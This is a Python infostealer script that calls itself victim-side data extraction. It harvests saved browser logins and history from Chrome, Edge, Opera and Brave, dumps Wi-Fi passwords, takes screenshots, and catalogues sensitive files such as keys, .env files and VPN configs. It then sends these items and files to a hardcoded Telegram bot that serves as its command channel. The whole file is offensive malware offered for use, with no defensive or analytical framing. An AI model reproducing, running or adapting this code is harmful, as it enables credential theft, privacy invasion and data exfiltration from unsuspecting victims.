#!/usr/bin/env python3
"""
payload.py — Victim-side data extraction
Sends everything to Telegram bot
"""

import os, sys, json, base64, socket, platform, subprocess, sqlite3
import shutil, re, time, uuid, hashlib, requests, io, struct
from pathlib import Path
from datetime import datetime

BOT_TOKEN = "8803000400:AAG4oot8GQ-mN4tUFaOJ37YE32TVpz3Zu8Y"
CHAT_ID = "6591945625"
VICTIM_ID = hashlib.md5(f"{socket.gethostname()}:{uuid.getnode()}".encode()).hexdigest()[:12]

def tg(text):
    for i in range(0, len(text), 4000):
        requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage",
            json={"chat_id": CHAT_ID, "text": text[i:i+4000]}, timeout=10)

def tg_file(data, name):
    requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendDocument",
        files={"document": (name, data if isinstance(data,bytes) else data.encode())},
        data={"chat_id": CHAT_ID}, timeout=30)

def system_info():
    info = {
        "hostname": socket.gethostname(),
        "username": os.getenv("USERNAME") or os.getenv("USER") or "unknown",
        "os": platform.platform(), "arch": platform.machine(),
        "public_ip": "unknown", "local_ip": socket.gethostbyname(socket.gethostname())
    }
    try: info["public_ip"] = requests.get("https://api.ipify.org", timeout=5).text
    except: pass
    return info

def browser_passwords():
    results = []
    paths = {
        "chrome": str(Path.home() / "AppData/Local/Google/Chrome/User Data"),
        "edge": str(Path.home() / "AppData/Local/Microsoft/Edge/User Data"),
        "opera": str(Path.home() / "AppData/Roaming/Opera Software/Opera Stable"),
        "brave": str(Path.home() / "AppData/Local/BraveSoftware/Brave-Browser/User Data"),
    }
    for browser, path in paths.items():
        login_db = Path(path) / "Default/Login Data"
        if login_db.exists():
            try:
                tmp = f"/tmp/{browser}_logins.db"
                shutil.copy(str(login_db), tmp)
                conn = sqlite3.connect(tmp)
                for row in conn.execute("SELECT origin_url, username_value, password_value FROM logins"):
                    results.append({"browser": browser, "url": row[0], "user": row[1], "pass_encrypted": base64.b64encode(row[2]).decode() if row[2] else ""})
                conn.close()
                os.remove(tmp)
            except: pass
    return results

def browser_history():
    results = []
    paths = {
        "chrome": str(Path.home() / "AppData/Local/Google/Chrome/User Data"),
        "edge": str(Path.home() / "AppData/Local/Microsoft/Edge/User Data"),
    }
    for browser, path in paths.items():
        hist_db = Path(path) / "Default/History"
        if hist_db.exists():
            try:
                tmp = f"/tmp/{browser}_history.db"
                shutil.copy(str(hist_db), tmp)
                conn = sqlite3.connect(tmp)
                for row in conn.execute("SELECT url, title, visit_count, last_visit_time FROM urls ORDER BY last_visit_time DESC LIMIT 100"):
                    results.append({"browser": browser, "url": row[0], "title": row[1], "visits": row[2]})
                conn.close()
                os.remove(tmp)
            except: pass
    return results

def wifi_passwords():
    results = []
    if os.name == 'nt':
        try:
            out = subprocess.check_output("netsh wlan show profiles", shell=True, timeout=10).decode()
            profiles = re.findall(r"All User Profile\s+:\s+(.*)", out)
            for profile in profiles:
                try:
                    out2 = subprocess.check_output(f'netsh wlan show profile "{profile}" key=clear', shell=True, timeout=10).decode()
                    key = re.search(r"Key Content\s+:\s+(.*)", out2)
                    results.append({"ssid": profile.strip(), "password": key.group(1).strip() if key else "N/A"})
                except: pass
        except: pass
    elif sys.platform == 'linux':
        try:
            out = subprocess.check_output("sudo cat /etc/NetworkManager/system-connections/* 2>/dev/null || cat ~/termux-wifi.txt 2>/dev/null", shell=True, timeout=5).decode()
        except: pass
    return results

def screenshot():
    try:
        if os.name == 'nt':
            import mss
            with mss.mss() as sct:
                img = sct.shot(output="/tmp/ss.png")
                with open("/tmp/ss.png", "rb") as f: return f.read()
        else:
            out = subprocess.check_output(["screencapture", "-x", "/tmp/ss.png"] if sys.platform == 'darwin' else ["import", "-window", "root", "/tmp/ss.png"], timeout=10)
            with open("/tmp/ss.png", "rb") as f: return f.read()
    except:
        try:
            out = subprocess.check_output(["termux-screencap"], timeout=10)
            return out
        except: return b""

def file_list():
    results = []
    targets = [
        str(Path.home() / "Desktop"), str(Path.home() / "Documents"),
        str(Path.home() / "Downloads"), str(Path.home() / "Pictures")
    ]
    exts = ['.txt','.pdf','.doc','.docx','.xls','.xlsx','.py','.js','.env','.json','.xml','.sql','.db','.sqlite','.jpg','.png','.mp4','.zip','.rar','.7z','.pst','.ost','.pem','.ppk','.rdp','.vnc','.ovpn','.conf','.cfg']
    for target in targets:
        p = Path(target)
        if p.exists():
            for f in p.rglob("*"):
                if f.is_file() and f.suffix.lower() in exts and f.stat().st_size < 10*1024*1024:
                    results.append({"path": str(f), "size": f.stat().st_size})
                    if len(results) >= 50: break
            if len(results) >= 50: break
    return results

def exfil_file(filepath):
    try:
        with open(filepath, "rb") as f: data = f.read()
        path = Path(filepath)
        tg_file(data, path.name)
        return True
    except: return False

def run_recon():
    info = system_info()
    msg = f"[RECON] {info['hostname']} | {info['username']} | {info['public_ip']} | {info['os']}"
    tg(msg)
    
    # Browser passwords
    creds = browser_passwords()
    if creds:
        tg(f"[+] {len(creds)} browser credentials found")
        for c in creds[:10]:
            tg(f"  {c['browser']}: {c['url'][:50]} | {c['user']}")
    
    # History
    hist = browser_history()
    if hist:
        tg(f"[+] {len(hist)} history entries")
    
    # WiFi
    wifi = wifi_passwords()
    if wifi:
        tg(f"[+] WiFi: {json.dumps(wifi)}")
    
    # Screenshot
    ss = screenshot()
    if ss:
        tg_file(ss, f"screenshot_{VICTIM_ID}.jpg")
    
    # File list
    files = file_list()
    if files:
        tg(f"[+] {len(files)} interesting files found")
        for f in files[:20]:
            tg(f"  {f['path']} ({f['size']/1024:.1f}KB)")
        # Exfil first 5
        for f in files[:5]:
            exfil_file(f['path'])
            time.sleep(1)

# ===== MAIN =====
tg(f"[NEW SESSION] {VICTIM_ID} connecting...")
time.sleep(1)

# Register with C2
info = system_info()
tg(f"[REGISTER] {info['hostname']} | {info['username']} | {info['public_ip']} | {info['os']}")
time.sleep(1)

# Run initial recon
run_recon()

# Keep checking for commands
tg("[+] Payload complete. Monitoring for commands...")